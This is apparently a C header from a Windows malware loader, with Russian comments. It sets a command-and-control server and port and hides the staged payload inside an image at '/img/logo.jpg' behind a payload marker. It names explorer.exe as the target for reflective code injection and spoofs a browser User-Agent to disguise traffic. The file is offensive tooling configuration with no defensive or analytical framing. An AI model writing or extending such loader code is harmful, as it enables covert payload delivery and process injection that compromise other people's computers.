#pragma once
#include <windows.h>
#include <winhttp.h>

// ---------------------------------------------------------------------------
// Статическая конфигурация лоадера.
//
// ВНИМАНИЕ: этот файл ГЕНЕРИРУЕТСЯ скриптом build.py из config.h.in.
//            Редактируй config.h.in, а не этот файл.
//            Значения подставляются на этапе сборки: python build.py --host ... --port ...
// ---------------------------------------------------------------------------

// C2 (совпадает с listener'ом в server2)
static const wchar_t* C2_HOST     = L"192.168.0.104";
static const INTERNET_PORT C2_PORT = 8443;

// Протокол: true = HTTPS, false = HTTP
static const bool C2_SECURE       = true;

// Эндпоинт стейджинга на сервере (server2: mux.HandleFunc("/img/logo.jpg", stage.Handler))
static const wchar_t* STAGE_PATH   = L"/img/logo.jpg";

// Маркер в картинке, после которого лежит base64-JSON {key,iv,blob}
static const char* PAYLOAD_MARKER  = "<<PAYLOAD>>";

// Целевой процесс для reflective-инъекции.
// explorer.exe есть всегда в пользовательской сессии; RuntimeBroker.exe
// отсутствует на части редакций Windows.
static const wchar_t* TARGET_PROCESS = L"explorer.exe";

// User-Agent для HTTP-запросов (переопределяет дефолт в network.cpp, если задан)
static const wchar_t* USER_AGENT    = L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36";
